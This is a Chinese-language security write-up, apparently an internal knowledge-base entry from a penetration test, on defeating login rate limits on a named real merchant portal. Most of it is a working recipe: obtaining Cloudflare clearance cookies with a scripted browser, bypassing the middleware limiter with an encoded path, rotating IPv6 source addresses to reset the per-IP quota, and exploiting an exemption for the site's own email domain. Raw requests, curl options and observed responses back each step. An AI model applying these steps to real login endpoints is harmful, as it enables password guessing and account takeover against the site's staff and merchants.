# mch 商户后台登录：应用层二次限频 Er12 的两个失效点

## 一句话
`POST /login%2fdo`（→ `LoginController::do`）在 middleware 层 429 之外还有一道应用层二次限频，
返回 `Operation too frequent. Please try again later. (Er12)`。它：
1) 按**精确源 IP（/128）**计数，每 IP 只放行 **5 次**口令核验，第 6 次起封锁（实测 576s 后仍锁，≥9.6 分钟）；
2) 对 **username 属于目标自身域（@seagm.com）** 的请求**完全不生效**——同出口 45 秒内 12 发零 Er12。

⇒ 对真实员工/商户账号做口令强度验证，实际上没有有效频率防护：
换 /64 内任意一个 /128 即重置配额（IPv6 地址池可无限轮换），或直接用域内地址即绕过计数。

## 与另一条限频的关系（两层，别混）
```
边缘/middleware 层：按未解码原始 URI 前缀 "/login/" 计数 → 字面 /login/do 第 3 发 429 retry-after
                    绕过：POST /login%2fdo（kb#50252）
应用层 LoginController：按 源 IP /128 计数 5 次 → 第 6 发 Er12（HTTP 200 业务 JSON）
                    绕过：换 IPv6 地址；或 username 用 @seagm.com 域（本条目）
```
两层必须分别取证：编码路径只解决第一层，进入控制器后仍会被 Er12 拦。

## 前置条件
1. 过 Cloudflare Managed Challenge：真浏览器（Playwright + xvfb headful/headless 均可）在**目标出口 IP** 上过盾，
   取 `cf_clearance`；它绑定「出口 IP + UA」，换 IP 必须重取。
2. 可控多个 IPv6 出口：本机在一个 /48 内任选源地址，每个 /128 独立计数。
   `curl --interface <addr>`，或自建 SOCKS5 按请求绑定源地址。
3. 直连：`curl --noproxy '*'`，并加 `--path-as-is` 保留 `%2f`。
4. 不需要任何账号。

## 复现（五步，全部单变量对照）

### 步骤 1：进入控制器，空体不计数
```http
POST /login%2fdo HTTP/2
Host: mch.seagm.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Cookie: cf_clearance=<出口A>
Content-Type: application/x-www-form-urlencoded

（空体）
```
→ `200 / 45B  {"code":-1,"message":"Please enter username"}`

### 步骤 2：同一 IP 连发 6 次外部域错误口令
```http
username=artx1%40example.invalid&password=Zq7mK2x   # 每次换用户名，间隔 5s，同一出口
```
结果：
```
第 1-5 次: 200 / 50B  {"code":-1,"message":"Invalid email or password."}
第 6 次  : 200 / 78B  {"code":-1,"message":"Operation too frequent. Please try again later. (Er12)"}
```
576 秒后同 IP 重发仍是 78B Er12。

### 步骤 3：换同 /64 内的另一个 /128
用该地址重新过盾拿 cf_clearance，在步骤 2 仍 Er12 的**同一秒**发同凭据：
```
200 / 50B  {"code":-1,"message":"Invalid email or password."}
```
⇒ 计数键是精确 /128（不是 /64、不是全局、不是 XFF 头）。

### 步骤 4：域豁免判据
换一个干净出口，45 秒内连发 12 次 `username=<域内地址>@seagm.com`
（含 2 个真实域内员工地址、6 个伪造域内地址，间隔 5s）：
```
12 × 200 / 57B  {"code":-1,"message":"Invalid email or password. (Er11)"}
```
零 Er12、零 429、零 Set-Cookie、无 2FA 提示。

### 步骤 5：排除「只是配额还没用完」
接步骤 4 同一出口，改发 4 个不同外部域（间隔 5s），再发第 5、第 6 个：
```
前 4 发: 200 / 50B Invalid email or password.
第 6 个外部域: 200 / 78B Er12
```
⇒ 外部域按 IP 累计；步骤 4 的 12 发域内请求没有计入该计数器。

## 机制推断
登录处理器按源 IP（`REMOTE_ADDR` 的完整地址）做失败计数，且对「域名为本站自有域」的账号
走了另一条分支（可能是跳过外部域才需要的防护，或内部账号白名单），导致该分支不受 Er12 约束。
未拿到源码确认，属行为级结论（配套线索：`/index.php` 静态下发源码的 kb#50258）。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 一直 429 `You have been rate limited.` | 打的是字面 /login/do，被 middleware 层拦；用 %2f |
| 换 IP 后仍 Er12 | 没真正换源地址（--interface 未生效），或 cf_clearance 与出口不匹配 |
| 编码路径返回 43KB 登录页 | %2f 被归一化，加 --path-as-is |
| 域内地址也 Er12 | 该实例无域豁免；换大小写/子域变体再判 |
| 403 + cf-mitigated: challenge | 没过盾 |

## 影响与边界
- 影响：登录口具备完整口令核验能力但无有效频率防护 → 可对已知/枚举到的员工或商户账号做在线口令强度验证。
- 边界：只证明限频失效，**未命中任何真实口令**；账号级锁定、后续 2FA 未观测。
- 复用时遵守授权范围，真实员工地址零投递。